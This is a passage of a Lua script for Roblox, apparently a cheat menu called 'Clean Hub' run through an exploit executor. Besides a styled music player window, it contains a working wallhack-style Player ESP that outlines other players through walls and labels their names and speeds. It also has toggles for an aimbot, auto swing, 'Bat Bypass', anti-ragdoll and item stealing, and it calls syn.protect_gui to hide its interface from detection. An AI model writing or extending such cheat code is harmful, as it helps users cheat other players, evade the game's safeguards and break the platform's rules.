			dock.BackgroundColor3=c:Lerp(black,0.86)
			dockGrad.Color=ColorSequence.new(c:Lerp(black,0.55),c:Lerp(black,0.93))
			dockStroke.Color=c:Lerp(white,0.15)
			for _,sl in ipairs(dockSlashes)do
				sl.BackgroundColor3=c
			end
			discStroke.Color=c
			discLabelGrad.Color=ColorSequence.new(c:Lerp(white,0.3),c:Lerp(black,0.3))
			discMark.TextColor3=onAccent
			seekGrad.Color=ColorSequence.new(c:Lerp(white,0.35),c)
			volumeGrad.Color=ColorSequence.new(c:Lerp(white,0.35),c)
			seekKnobStroke.Color=c
			volumeKnobStroke.Color=c
			playRing.Color=c
			for _,b in ipairs(volBars)do
				b.BackgroundColor3=light and white or c:Lerp(white,0.2)
			end
			M.render()
		end)
	end
	local windowConnections={}
	local musicScreen=Instance.new("ScreenGui")
	musicScreen.Name="CleanHubMusic"
	musicScreen.ResetOnSpawn=false
	musicScreen.IgnoreGuiInset=true
	musicScreen.DisplayOrder=gui.DisplayOrder+20
	musicScreen.Enabled=false
	musicScreen.ZIndexBehavior=Enum.ZIndexBehavior.Sibling
	pcall(function()
		if syn and syn.protect_gui then
			syn.protect_gui(musicScreen)
		end
	end)
	musicScreen.Parent=gui.Parent
	uiVisual.musicScreen=musicScreen
	Music.screen=musicScreen
	local window=Instance.new("Frame",musicScreen)
	window.Name="MusicWindow"
	window.Size,window.Position=UDim2.fromOffset(352,500),UDim2.fromOffset(20,20)
	window.BackgroundColor3,window.BorderSizePixel=C3(6,4,5),0
	window.ClipsDescendants,window.Active=true,true
	window.BackgroundTransparency=0
	Music.window=window
	local musicBackground=Instance.new("ImageLabel",window)
	musicBackground.Name="SelectedBackground"
	musicBackground.Size=UDim2.fromScale(1,1)
	musicBackground.Position=UDim2.fromScale(0,0)
	musicBackground.BackgroundTransparency=1
	musicBackground.ImageTransparency=1
	musicBackground.ScaleType=Enum.ScaleType.Crop
	musicBackground.ZIndex=1
	Instance.new("UICorner",musicBackground).CornerRadius=UDim.new(0,16)
	local musicShade=Instance.new("Frame",window)
	musicShade.Name="SelectedBackgroundShade"
	musicShade.Size=UDim2.fromScale(1,1)
	musicShade.BackgroundColor3=C3(0,0,0)
	musicShade.BackgroundTransparency=0
	musicShade.BorderSizePixel=0
	musicShade.ZIndex=2
	Instance.new("UICorner",musicShade).CornerRadius=UDim.new(0,16)
	local musicShadeGrad=Instance.new("UIGradient",musicShade)
	musicShadeGrad.Rotation=90
	musicShadeGrad.Transparency=NumberSequence.new({
		NumberSequenceKeypoint.new(0,0.42),
		NumberSequenceKeypoint.new(0.45,0.62),
		NumberSequenceKeypoint.new(1,0.32),
	})
	local musicTint=Instance.new("Frame",window)
	musicTint.Name="MusicTint"
	musicTint.Size=UDim2.fromScale(1,1)
	musicTint.BorderSizePixel=0
	musicTint.ZIndex=2
	Instance.new("UICorner",musicTint).CornerRadius=UDim.new(0,16)
	local musicTintGrad=Instance.new("UIGradient",musicTint)
	musicTintGrad.Rotation=35
	musicTintGrad.Transparency=NumberSequence.new({
		NumberSequenceKeypoint.new(0,0.6),
		NumberSequenceKeypoint.new(0.5,0.92),
		NumberSequenceKeypoint.new(1,0.7),
	})
	local musicSlashes={}
	for _,sp in ipairs({{0.56,3,0.8},{0.62,10,0.9},{0.67,2,0.82},{0.78,2,0.85},{0.83,7,0.92}})do
		local sl=Instance.new("Frame",window)
		sl.Name="MusicSlash"
		sl.AnchorPoint=Vector2.new(0.5,0)
		sl.Size=UDim2.fromOffset(sp[2],120)
		sl.Position=UDim2.new(sp[1],0,0,-40)
		sl.Rotation=22
		sl.BackgroundTransparency=sp[3]
		sl.BorderSizePixel=0
		sl.ZIndex=3
		local slg=Instance.new("UIGradient",sl)
		slg.Rotation=90
		slg.Transparency=NumberSequence.new({NumberSequenceKeypoint.new(0,1),NumberSequenceKeypoint.new(0.5,0),
			NumberSequenceKeypoint.new(1,1)})
		musicSlashes[#musicSlashes+1]=sl
	end
	local scanline=Instance.new("Frame",window)
	scanline.Name="MusicScanline"
	scanline.Size=UDim2.new(1,0,0,2)
	scanline.BackgroundColor3=RED
	scanline.BackgroundTransparency=0.8
	scanline.BorderSizePixel=0
	scanline.ZIndex=3
	local scanGrad=Instance.new("UIGradient",scanline)
	scanGrad.Transparency=NumberSequence.new({NumberSequenceKeypoint.new(0,1),NumberSequenceKeypoint.new(0.5,0),
		NumberSequenceKeypoint.new(1,1)})
	uiVisual.musicScanline=scanline
	local function syncMusicBackground()
		if not musicBackground.Parent or not bgImage then
			return
		end
		local image=bgImage.Image
		local visible=type(image)=="string"and image~=""and image~="rbxassetid://0"
		musicBackground.Image=visible and image or""
		musicBackground.Visible=visible
		musicBackground.ImageTransparency=visible and 0.32 or 1
	end
	syncMusicBackground()
	if bgImage then
		table.insert(windowConnections,bgImage:GetPropertyChangedSignal("Image"):Connect(syncMusicBackground))
	end
	Instance.new("UICorner",window).CornerRadius=UDim.new(0,16)
	local outline=Instance.new("UIStroke",window)
	outline.Name="MusicNeonBorder"
	outline.Color,outline.Transparency,outline.Thickness=Color3.new(1,1,1),0,2.2
	outline.ApplyStrokeMode=Enum.ApplyStrokeMode.Border
	local outlineGrad=Instance.new("UIGradient",outline)
	uiVisual.musicBorderGradient=outlineGrad
	local scale=Instance.new("UIScale",window)
	local viewportConnection
	local function fitMusic()
		if not window.Parent then
			return
		end
		local cam=workspace.CurrentCamera
		local vp=cam and cam.ViewportSize or Vector2.new(1920,1080)
		scale.Scale=math.min(1,math.max(0.2,(vp.X-16)/352),math.max(0.2,(vp.Y-16)/500))
		local pos=window.AbsolutePosition
		window.Position=UDim2.fromOffset(
			math.clamp(pos.X,8,math.max(8,vp.X-352*scale.Scale-8)),
			math.clamp(pos.Y,8,math.max(8,vp.Y-500*scale.Scale-8))
		)
	end
	local function hookMusicCamera()
		if viewportConnection then
			viewportConnection:Disconnect()
		end
		local cam=workspace.CurrentCamera
		if cam then
			viewportConnection=cam:GetPropertyChangedSignal("ViewportSize"):Connect(fitMusic)
		end
		fitMusic()
	end
	table.insert(windowConnections,workspace:GetPropertyChangedSignal("CurrentCamera"):Connect(hookMusicCamera))
	hookMusicCamera()
	local opened=false
	uiVisual.openMusic=function()
		musicScreen.Enabled=true
		fitMusic()
		if not opened then
			opened=true
			local cam=workspace.CurrentCamera
			local vp=cam and cam.ViewportSize or Vector2.new(1920,1080)
			window.Position=UDim2.fromOffset(math.max(8,(vp.X-352*scale.Scale)/2),
				math.max(8,(vp.Y-500*scale.Scale)/2))
		end
		pcall(uiVisual.applyTheme)
		if uiVisual.music and uiVisual.music.sync then
			uiVisual.music.sync()
		end
	end
	uiVisual.closeMusic=function()
		musicScreen.Enabled=false
	end
	local handle=Instance.new("TextButton",window)
	handle.Name="MusicDragHandle"
	handle.Size=UDim2.new(1,-48,0,46)
	handle.BackgroundTransparency,handle.Text=1,""
	handle.AutoButtonColor,handle.ZIndex=false,5
	local badge=Instance.new("Frame",handle)
	badge.Name="MusicBadge"
	badge.AnchorPoint=Vector2.new(0.5,0.5)
	badge.Position=UDim2.fromOffset(26,23)
	badge.Size=UDim2.fromOffset(22,22)
	badge.Rotation=45
	badge.BackgroundColor3=Color3.new(1,1,1)
	badge.BorderSizePixel=0
	badge.ZIndex=6
	Instance.new("UICorner",badge).CornerRadius=UDim.new(0,6)
	local badgeGrad=Instance.new("UIGradient",badge)
	badgeGrad.Rotation=45
	local badgeStroke=Instance.new("UIStroke",badge)
	badgeStroke.Color,badgeStroke.Thickness,badgeStroke.Transparency=Color3.new(1,1,1),1,0.1
	local badgeMark=Instance.new("TextLabel",handle)
	badgeMark.Name="MusicBadgeMark"
	badgeMark.AnchorPoint=Vector2.new(0.5,0.5)
	badgeMark.Position=UDim2.fromOffset(26,23)
	badgeMark.Size=UDim2.fromOffset(28,28)
	badgeMark.BackgroundTransparency=1
	badgeMark.Text=">_"
	badgeMark.Font=Enum.Font.Code
	badgeMark.TextSize=13
	badgeMark.ZIndex=7
	local title=Instance.new("TextLabel",handle)
	title.Name="MusicTitle"
	title.Position,title.Size=UDim2.fromOffset(48,8),UDim2.new(1,-56,0,18)
	title.BackgroundTransparency=1
	title.RichText=true
	title.Text='CLEAN <font color="#FF2233">HUB</font>'
	title.Font,title.TextSize=Enum.Font.GothamBlack,15
	title.TextColor3=Color3.new(1,1,1)
	title.TextXAlignment,title.ZIndex=Enum.TextXAlignment.Left,6
	local headerSub=Instance.new("TextLabel",handle)
	headerSub.Name="MusicSubtitle"
	headerSub.Position,headerSub.Size=UDim2.fromOffset(48,26),UDim2.new(1,-56,0,12)
	headerSub.BackgroundTransparency=1
	headerSub.Text="root@cleanhub:~$ music_player"
	headerSub.Font,headerSub.TextSize=Enum.Font.Code,10
	headerSub.TextXAlignment,headerSub.ZIndex=Enum.TextXAlignment.Left,6
	local close=Instance.new("TextButton",window)
	close.Name="CloseMusic"
	close.Size,close.Position=UDim2.fromOffset(30,30),UDim2.new(1,-40,0,8)
	close.BackgroundColor3,close.BorderSizePixel=C3(14,8,9),0
	close.BackgroundTransparency=0.15
	close.Text=""
	close.AutoButtonColor,close.ZIndex=false,8
	Instance.new("UICorner",close).CornerRadius=UDim.new(0,10)
	local closeStroke=Instance.new("UIStroke",close)
	closeStroke.ApplyStrokeMode=Enum.ApplyStrokeMode.Border
	closeStroke.Thickness,closeStroke.Transparency=1.2,0.35
	for _,r in ipairs({45,-45})do
		local xb=Instance.new("Frame",close)
		xb.AnchorPoint=Vector2.new(0.5,0.5)
		xb.Position=UDim2.fromScale(0.5,0.5)
		xb.Size=UDim2.fromOffset(14,3)
		xb.Rotation=r
		xb.BackgroundColor3=Color3.new(1,1,1)
		xb.BorderSizePixel=0
		xb.ZIndex=9
		Instance.new("UICorner",xb).CornerRadius=UDim.new(1,0)
	end
	close.MouseEnter:Connect(function()
		close.BackgroundColor3=uiVisual.theme():Lerp(Color3.new(0,0,0),0.35)
	end)
	close.MouseLeave:Connect(function()
		close.BackgroundColor3=C3(14,8,9)
	end)
	close.Activated:Connect(uiVisual.closeMusic)
	local dragging,pointer,start,origin
	handle.InputBegan:Connect(function(input)
		if input.UserInputType~=Enum.UserInputType.MouseButton1 and input.UserInputType~=Enum.UserInputType.Touch then
			return
		end
		dragging,pointer,start,origin=true,input,input.Position,window.AbsolutePosition
	end)
	table.insert(windowConnections,UIS.InputChanged:Connect(function(input)
		if not dragging or(input~=pointer and input.UserInputType~=Enum.UserInputType.MouseMovement)then
			return
		end
		window.Position=UDim2.fromOffset(origin.X+input.Position.X-start.X,origin.Y+input.Position.Y-start.Y)
		fitMusic()
	end))
	table.insert(windowConnections,UIS.InputEnded:Connect(function(input)
		if input==pointer or input.UserInputType==Enum.UserInputType.MouseButton1 then
			dragging,pointer,start,origin=false,nil,nil,nil
		end
	end))
	local body=Instance.new("ScrollingFrame",window)
	body.Name="MusicContent"
	body.Position,body.Size=UDim2.fromOffset(8,48),UDim2.new(1,-16,1,-56)
	body.BackgroundTransparency,body.BorderSizePixel,body.ZIndex=1,0,4
	uiVisual.mountMusic(body)
	uiVisual.onTheme(function(c,light)
		local wht,blk=Color3.new(1,1,1),Color3.new(0,0,0)
		local onAccent=light and C3(14,6,8)or wht
		musicTint.BackgroundColor3=c
		for _,sl in ipairs(musicSlashes)do
			sl.BackgroundColor3=c
		end
		outlineGrad.Color=ColorSequence.new({
			ColorSequenceKeypoint.new(0,c),
			ColorSequenceKeypoint.new(0.3,c:Lerp(wht,0.75)),
			ColorSequenceKeypoint.new(0.5,c),
			ColorSequenceKeypoint.new(0.8,c:Lerp(blk,0.45)),
			ColorSequenceKeypoint.new(1,c),
		})
		badgeGrad.Color=ColorSequence.new(c:Lerp(wht,0.3),c:Lerp(blk,0.3))
		badgeMark.TextColor3=onAccent
		headerSub.TextColor3=c:Lerp(wht,0.45)
		closeStroke.Color=c
	end)
	table.insert(windowConnections,gui.Destroying:Connect(function()
		if musicScreen.Parent then
			musicScreen:Destroy()
		end
	end))
	musicScreen.Destroying:Connect(function()
		if viewportConnection then
			viewportConnection:Disconnect()
		end
		for _,connection in ipairs(windowConnections)do
			pcall(function()
				connection:Disconnect()
			end)
		end
		Music.open,Music.close=nil,nil
	end)
	Music.open=uiVisual.openMusic
	Music.close=uiVisual.closeMusic
	Music.ready=true
end
do
	local ok,err=pcall(Music.build)
	if not ok then
		warn("[clean hub] music player: "..tostring(err))
		if Music.rowLabel then
			Music.rowLabel.Text="Music Player (error)"
		end
	end
end
local PlayerESP={enabled=false,data={},conns={}}
local function removePlayerEsp(player)
	local record=PlayerESP.data[player]
	if not record then
		return
	end
	if record.highlight then
		pcall(function()
			record.highlight:Destroy()
		end)
	end
	if record.billboard then
		pcall(function()
			record.billboard:Destroy()
		end)
	end
	for _,conn in ipairs(record.conns or{})do
		pcall(function()
			conn:Disconnect()
		end)
	end
	PlayerESP.data[player]=nil
end
local function createPlayerEsp(player,character)
	if not PlayerESP.enabled or player==LP then
		return
	end
	removePlayerEsp(player)
	if not character or not character.Parent then
		return
	end
	local root=character:FindFirstChild("HumanoidRootPart")or character:WaitForChild("HumanoidRootPart",5)
	local head=character:FindFirstChild("Head")or character:WaitForChild("Head",5)
	if not root or not head or not PlayerESP.enabled then
		return
	end
	local highlight=Instance.new("Highlight")
	highlight.Name="CleanHubPlayerESP"
	highlight.Adornee=character
	highlight.FillColor=Color3.fromRGB(35,35,35)
	highlight.FillTransparency=0.72
	highlight.OutlineColor=Color3.fromRGB(245,245,245)
	highlight.OutlineTransparency=0
	highlight.DepthMode=Enum.HighlightDepthMode.AlwaysOnTop
	highlight.Parent=character
	local billboard=Instance.new("BillboardGui")
	billboard.Name="CleanHubPlayerESPTag"
	billboard.Adornee=head
	billboard.Size=UDim2.new(0,124,0,34)
	billboard.StudsOffset=Vector3.new(0,2.7,0)
	billboard.AlwaysOnTop=true
	billboard.LightInfluence=0
	billboard.Parent=head
	local frame=Instance.new("Frame",billboard)
	frame.Size=UDim2.new(1,0,1,0)
	frame.BackgroundColor3=Color3.fromRGB(18,18,18)
	frame.BackgroundTransparency=0.14
	frame.BorderSizePixel=0
	Instance.new("UICorner",frame).CornerRadius=UDim.new(0,9)
	local stroke=Instance.new("UIStroke",frame)
	stroke.Color=Color3.fromRGB(170,170,170)
	stroke.Thickness=1
	stroke.Transparency=0.08
	local speedLabel=Instance.new("TextLabel",frame)
	speedLabel.Size=UDim2.new(1,-10,0,17)
	speedLabel.Position=UDim2.new(0,5,0,2)
	speedLabel.BackgroundTransparency=1
	speedLabel.Text="0 speed"
	speedLabel.TextColor3=Color3.fromRGB(255,255,255)
	speedLabel.Font=Enum.Font.GothamBlack
	speedLabel.TextSize=15
	speedLabel.TextXAlignment=Enum.TextXAlignment.Center
	speedLabel.TextYAlignment=Enum.TextYAlignment.Center
	speedLabel.TextStrokeTransparency=0.38
	speedLabel.TextStrokeColor3=Color3.new(0,0,0)
	local nameLabel=Instance.new("TextLabel",frame)
	nameLabel.Size=UDim2.new(1,-10,0,11)
	nameLabel.Position=UDim2.new(0,5,0,19)
	nameLabel.BackgroundTransparency=1
	nameLabel.Text=player.Name
	nameLabel.TextColor3=Color3.fromRGB(180,180,180)
	nameLabel.Font=Enum.Font.GothamBold
	nameLabel.TextSize=10
	nameLabel.TextXAlignment=Enum.TextXAlignment.Center
	nameLabel.TextYAlignment=Enum.TextYAlignment.Center
	nameLabel.TextStrokeTransparency=0.58
	nameLabel.TextStrokeColor3=Color3.new(0,0,0)
	local conn=RunService.Heartbeat:Connect(function()
		if not PlayerESP.enabled or not root.Parent then
			return
		end
		local velocity=root.AssemblyLinearVelocity or root.Velocity
		speedLabel.Text=string.format("%d speed",math.floor(Vector3.new(velocity.X,0,velocity.Z).Magnitude+0.5))
		nameLabel.Text=player.Name
		local camera=workspace.CurrentCamera
		if camera then
			local factor=1-0.37*math.clamp(((camera.CFrame.Position-root.Position).Magnitude-35)/(140-35),0,1)
			billboard.Size=UDim2.new(0,math.max(78,math.floor(124*factor)),0,math.max(22,math.floor(34*factor)))
			speedLabel.TextSize=math.max(10,math.floor(15*factor))
			nameLabel.TextSize=math.max(7,math.floor(10*factor))
		end
	end)
	PlayerESP.data[player]={highlight=highlight,billboard=billboard,conns={conn}}
end
local function connectPlayerEsp(player)
	if player==LP or not PlayerESP.enabled then
		return
	end
	if player.Character then
		task.spawn(createPlayerEsp,player,player.Character)
	end
	local conn=player.CharacterAdded:Connect(function(character)
		task.spawn(createPlayerEsp,player,character)
	end)
	table.insert(PlayerESP.conns,conn)
end
local function setPlayerEsp(enabled)
	PlayerESP.enabled=enabled==true
	State.playerEspEnabled=PlayerESP.enabled
	if PlayerESP.enabled then
		for _,player in ipairs(Players:GetPlayers())do
			connectPlayerEsp(player)
		end
		table.insert(PlayerESP.conns,Players.PlayerAdded:Connect(connectPlayerEsp))
		table.insert(PlayerESP.conns,Players.PlayerRemoving:Connect(removePlayerEsp))
	else
		for _,conn in ipairs(PlayerESP.conns)do
			pcall(function()
				conn:Disconnect()
			end)
		end
		PlayerESP.conns={}
		for player in pairs(PlayerESP.data)do
			removePlayerEsp(player)
		end
	end
	if UI.toggles.playerEsp then
		UI.toggles.playerEsp(PlayerESP.enabled)
	end
end
makeGapInCol(rightCol,2)
makeSectionHeaderInCol(rightCol,"Combat")
makeGapInCol(rightCol,2)
UI.toggles.antiRagdoll=makeToggleRowInCol(rightCol,"Anti Ragdoll",false,function(on)
	State.antiRagdollEnabled=on
	if on then
		AntiRagdoll.start()
	else
		AntiRagdoll.stop()
	end
end)
UI.toggles.batCounter=makeToggleRowInCol(rightCol,"Bat Counter",false,function(on)
	State.batCounterEnabled=on
	if on then
		BatCounter.start()
	else
		BatCounter.stop()
	end
end)
UI.toggles.medusaCounter=makeToggleRowInCol(rightCol,"Medusa Counter",false,function(on)
	State.medusaCounterEnabled=on
	if on then
		Medusa.setup(LP.Character)
	else
		Medusa.stop()
	end
end)
Perf.aimSpeedBox=makeInputRowInCol(rightCol,"Aimbot Speed",State.aimbotSpeed,function(n)
	State.aimbotSpeed=math.clamp(math.floor(n+0.5),8,120)
	if Perf.aimSpeedBox then
		Perf.aimSpeedBox.Text=tostring(State.aimbotSpeed)
	end
end)
Perf.aimLaggerSpeedBox=makeInputRowInCol(rightCol,"Aimbot Lagger Speed",State.aimbotLaggerSpeed,function(n)
	State.aimbotLaggerSpeed=math.clamp(math.floor(n+0.5),8,120)
	if Perf.aimLaggerSpeedBox then
		Perf.aimLaggerSpeedBox.Text=tostring(State.aimbotLaggerSpeed)
	end
end)
Perf.setSwingVisual=makeToggleRowInCol(rightCol,"Auto Swing",State.autoSwingEnabled,function(on)
	State.autoSwingEnabled=on
end)
makeGapInCol(rightCol,4)
makeSectionHeaderInCol(rightCol,"Bat Bypass")
makeGapInCol(rightCol,2)
UI.menuToggles.batBypass=makeToggleRowInCol(rightCol,"Bat Bypass",false,function(on)
	if BatBypass.isOn()~=on then
		BatBypass.toggle()
	end
end,"batBypass")
UI.setBatBypassMode=makeSegmentRowInCol(rightCol,"Mode",{"V1","V2","V3"},BatBypass.mode,function(mode)
	BatBypass.setMode(mode)
end)
makeKeyOnlyRow(rightCol,"Mode Bind","batBypassMode")
Perf.batBypassSpeedBox=makeInputRowInCol(rightCol,"Speed V2/V3",State.batBypassSpeed,function(n)
	State.batBypassSpeed=math.clamp(math.floor(n+0.5),1,200)
	if Perf.batBypassSpeedBox then
		Perf.batBypassSpeedBox.Text=tostring(State.batBypassSpeed)
	end
end)
makeGapInCol(rightCol,4)
makeSectionHeaderInCol(rightCol,"Visual")
makeGapInCol(rightCol,2)
UI.toggles.antiLag=makeToggleRowInCol(rightCol,"Anti Lag",false,function(on)
	if on then
		Perf.enableAntiLag()
	else
		Perf.disableAntiLag()
	end
end)
Perf.setPotatoVisual=makeToggleRowInCol(rightCol,"Potato Graphics",false,function(on)
	if on then
		Perf.enablePotato()
	else
		Perf.disablePotato()
	end
	State.potatoGraphicsEnabled=on
end)
UI.toggles.playerEsp=makeToggleRowInCol(rightCol,"Player ESP",false,setPlayerEsp)
UI.skyLabel=makeSelectorRowInCol(rightCol,"Sky Theme",displayModeName(Sky.current),function(direction)
	Sky.step(direction)
end)
UI.animLabel=makeSelectorRowInCol(rightCol,"Anim Pack",displayModeName(Anim.current),function(direction)
	local packName
	if direction<0 then
		packName="OFF"
	else
		local order=Anim.order
		local idx=1
		for i,entry in ipairs(order)do
			if entry[2]==Anim.current then
				idx=i
				break
			end
		end
		local newIdx=idx+1
		if newIdx>#order then
			newIdx=1
		end
		packName=order[newIdx][2]
	end
	if packName=="OFF"then
		Anim.stop()
	else
		Anim.start(packName)
	end
end)
UI.setBackgroundPreview=makeImageSelectorRowInCol(rightCol,"Color Theme",function(direction)
	applyMenuBackground((Theme.i-1+direction)%#Theme.list+1)
end)
UI.toggles.xmas=makeToggleRowInCol(rightCol,"Xmas Mode",Theme.list[Theme.i].xmas==true,function(on)
	local xmasIndex=nil
	for index,t in ipairs(Theme.list)do
		if t.xmas then
			xmasIndex=index
		end
	end
	if on then
		if not Theme.list[Theme.i].xmas then
			Xmas.prevTheme=Theme.i
		end
		if xmasIndex and Theme.i~=xmasIndex then
			applyMenuBackground(xmasIndex)
		end
	elseif Theme.list[Theme.i].xmas then
		local back=Xmas.prevTheme
		if not back or not Theme.list[back]or Theme.list[back].xmas then
			back=1
		end
		applyMenuBackground(back)
	end
end)
applyMenuBackground()
makeGapInCol(rightCol,4)
makeSectionHeaderInCol(rightCol,"Interface")
makeGapInCol(rightCol,2)
local _,setUIScaleValue=makePercentSelectorInCol(rightCol,"UI Scale",100,function(value)
	uiScalePercent=value
	uiScaleObj.Scale=deviceScale*uiScalePercent/100
end)
local _,setButtonScaleValue=makePercentSelectorInCol(rightCol,"Button Scale",100,function(value)
	buttonScalePercent=value
	local scale=buttonScalePercent/100
	if mobilePanel then
		mobilePanel.Size=UDim2.new(0,PANEL_W*scale,0,PANEL_H*scale)
	end
	for _,ref in pairs(UI.stack)do
		if ref.frame and ref.baseX~=nil then
			ref.frame.Size=UDim2.new(0,BTN_W*scale,0,BTN_H*scale)
			ref.defaultPos=UDim2.new(0,ref.baseX*scale,0,ref.baseY*scale)
			local saved=ref.key and State.buttonPositions[ref.key]
			local sx=type(saved)=="table"and tonumber(saved.x)
			local sy=type(saved)=="table"and tonumber(saved.y)
			if sx and sy then
				ref.frame.Position=UDim2.new(0,sx*scale,0,sy*scale)
			else
				ref.frame.Position=ref.defaultPos
			end
			if ref.image then
				ref.image.Size=UDim2.new(0,PANEL_W*scale,0,PANEL_H*scale)
				ref.image.Position=UDim2.new(0,-ref.baseX*scale,0,-ref.baseY*scale)
			end
		end
	end
end)
local _,setStealScaleValue=makePercentSelectorInCol(rightCol,"Steal Scale",100,function(value)
	stealScalePercent=value
	if stealScaleObj then
		stealScaleObj.Scale=stealScalePercent/100
		if Steal.frame then
			task.defer(function()
				if Steal.frame and Steal.frame.Parent then
					Positions.fitStealBar()
					Positions.savePanel()
					Positions.saveStealBar()
				end
			end)
		end
	end
end)
Perf.setEditVisual=makeToggleRowInCol(rightCol,"Edit Button",false,function(on)
	if on and State.uiLocked then
		State.editMode=false
		Perf.setEditVisual(false)
		return
	end
	State.editMode=on
end)
UI.toggles.lockUI=makeToggleRowInCol(rightCol,"Lock UI",false,function(on)
	State.uiLocked=on
	refreshHeaderLock()
	if on and State.editMode then
		State.editMode=false
		Perf.setEditVisual(false)
	end
end)
Perf.setHideVisual=makeToggleRowInCol(rightCol,"Hide Button",false,function(on)
	Perf.applyHideButtons(on)
end)
makeKeyOnlyRow(rightCol,"Hide Menu","guiHide")
local resetWrap=Instance.new("Frame")
resetWrap.Size=UDim2.new(1,0,0,34)
resetWrap.BackgroundTransparency=1
resetWrap.BorderSizePixel=0
local resetBtn=Instance.new("TextButton",resetWrap)
resetBtn.Size=UDim2.new(1,-12,0,24)
resetBtn.Position=UDim2.new(0,6,0,5)
resetBtn.BackgroundColor3=C.btnBg
resetBtn.BackgroundTransparency=0.1
resetBtn.BorderSizePixel=0
resetBtn.Text="RESET POSITIONS"
resetBtn.TextColor3=C.btnTxt
resetBtn.Font=Enum.Font.GothamBold
resetBtn.TextSize=10
resetBtn.ZIndex=5
mkCorner(resetBtn,4)
mkStroke(resetBtn,C.btnBorder,1)
resetBtn.MouseEnter:Connect(function()
	TweenService:Create(resetBtn,TweenInfo.new(0.1),{BackgroundColor3=C.btnHov}):Play()
end)
resetBtn.MouseLeave:Connect(function()
	TweenService:Create(resetBtn,TweenInfo.new(0.1),{BackgroundColor3=C.btnBg}):Play()
end)
resetBtn.MouseButton1Click:Connect(function()
	mainOuter.Position=UDim2.new(0,10,0,85)
	State.buttonPositions={}
	for _,ref in pairs(UI.stack)do
		if ref.frame then
			TweenService:Create(ref.frame,TweenInfo.new(0.35,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{
				Position=ref.defaultPos,
			}):Play()
		end
	end
	if mobilePanel then
		TweenService:Create(mobilePanel,TweenInfo.new(0.35,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{
			Position=DEFAULT_PANEL_POS,
		}):Play()
		task.wait(0.1)
		Positions.savePanel()
	end
	Config.request()
	resetBtn.Text="RESET"
	task.delay(1.2,function()
		if resetBtn and resetBtn.Parent then
			resetBtn.Text="RESET POSITIONS"
		end
	end)
end)
addToColumn(rightCol,resetWrap)
makeGapInCol(rightCol,4)
local fw=Instance.new("Frame")
fw.Size=UDim2.new(1,0,0,16)
fw.BackgroundTransparency=1
fw.BorderSizePixel=0
local fl=Instance.new("TextLabel",fw)
fl.Size=UDim2.new(1,0,1,0)
fl.BackgroundTransparency=1
fl.Text="clean hub v1.1 · made by cry"
fl.TextColor3=C.redSoft
fl.Font=Enum.Font.Gotham
fl.TextSize=8
fl.TextXAlignment=Enum.TextXAlignment.Center
addToColumn(rightCol,fw)
local function createProgressBar()
	local ZB=15
	local BAR_W,BAR_H=300,66
	local TRACK_X,TRACK_Y,TRACK_W,TRACK_H=12,28,224,14
	local DEFAULT_BAR_POS=UDim2.new(0.5,-BAR_W/2,1,-(BAR_H+34))
	local TONE=Steal.tones
	local RED,BLOOD,ROSE,INK,MUTED,TRACK_EDGE,MODE_SEQ,MODE_ACCENT
	local function palette()
		local c=Theme.c
		RED,BLOOD,ROSE,INK,MUTED,TRACK_EDGE=c(255,34,51),c(120,0,16),c(255,200,205),c(255,240,242),c(170,120,128),c(110,16,28)
		MODE_SEQ={
			V1=ColorSequence.new({
				ColorSequenceKeypoint.new(0,BLOOD),
				ColorSequenceKeypoint.new(0.55,c(220,20,40)),
				ColorSequenceKeypoint.new(1,c(255,90,104)),
			}),
			V2=ColorSequence.new({
				ColorSequenceKeypoint.new(0,c(200,0,30)),
				ColorSequenceKeypoint.new(0.55,RED),
				ColorSequenceKeypoint.new(1,ROSE),
			}),
		}
		MODE_ACCENT={V1=c(220,20,40),V2=c(255,60,78)}
	end
	palette()
	local SHADOW=Color3.fromRGB(0,0,0)
	local function round(object,px)
		local c=Instance.new("UICorner",object)
		c.CornerRadius=px and UDim.new(0,px)or UDim.new(1,0)
		return c
	end
	local function label(parent,props)
		local l=Instance.new("TextLabel")
		l.BackgroundTransparency=1
		l.BorderSizePixel=0
		for key,value in pairs(props)do
			l[key]=value
		end
		l.Parent=parent
		return l
	end
	local pbFrame=Instance.new("Frame",floatingGui)
	Steal.frame=pbFrame
	pbFrame.Name="StealProgressBar"
	pbFrame.Size=UDim2.new(0,BAR_W,0,BAR_H)
	stealScaleObj=Instance.new("UIScale",pbFrame)
	stealScaleObj.Scale=stealScalePercent/100
	pbFrame.Position=DEFAULT_BAR_POS
	local saved=Positions.stealBar
	if saved and type(saved.XScale)=="number"and type(saved.XOffset)=="number"
		and type(saved.YScale)=="number"and type(saved.YOffset)=="number"then
		pbFrame.Position=UDim2.new(saved.XScale,saved.XOffset,saved.YScale,saved.YOffset)
	end
	pbFrame.BackgroundTransparency=1
	pbFrame.BorderSizePixel=0
	pbFrame.Active=true
	pbFrame.ZIndex=ZB
	local glow=Instance.new("Frame",pbFrame)
	glow.Name="Glow"
	glow.Size=UDim2.new(1,14,1,14)
	glow.Position=UDim2.new(0,-7,0,-7)
	glow.BackgroundColor3=SHADOW
	glow.BackgroundTransparency=0.75
	glow.BorderSizePixel=0
	glow.ZIndex=ZB
	round(glow,21)
	local panel=Instance.new("Frame",pbFrame)
	panel.Name="Panel"
	panel.Size=UDim2.new(1,0,1,0)
	panel.BackgroundColor3=Color3.fromRGB(10,3,5)
	panel.BackgroundTransparency=0.04
	panel.BorderSizePixel=0
	panel.ClipsDescendants=true
	panel.ZIndex=ZB+1
	round(panel,14)
	local edge=Instance.new("UIStroke",panel)
	edge.ApplyStrokeMode=Enum.ApplyStrokeMode.Border
	edge.Color=Color3.fromRGB(255,255,255)
	edge.Thickness=1.6
	edge.Transparency=0.45
	local edgeGrad=Instance.new("UIGradient",edge)
	edgeGrad.Color=ColorSequence.new({
		ColorSequenceKeypoint.new(0,RED),
		ColorSequenceKeypoint.new(0.35,ROSE),
		ColorSequenceKeypoint.new(0.7,BLOOD),
		ColorSequenceKeypoint.new(1,RED),
	})
	local barBg=Instance.new("ImageLabel",panel)
	barBg.Name="MenuImageBackground"
	barBg.Size=UDim2.new(1,0,1,0)
	barBg.BackgroundTransparency=1
	barBg.BorderSizePixel=0
	barBg.ScaleType=Enum.ScaleType.Crop
	barBg.ImageTransparency=MENU_BG_T
	barBg.ZIndex=ZB
	round(barBg,14)
	local tint=Instance.new("Frame",panel)
	tint.Size=UDim2.new(1,0,1,0)
	tint.BackgroundColor3=Color3.fromRGB(255,255,255)
	tint.BackgroundTransparency=0.55
	tint.BorderSizePixel=0
	tint.ZIndex=ZB+1
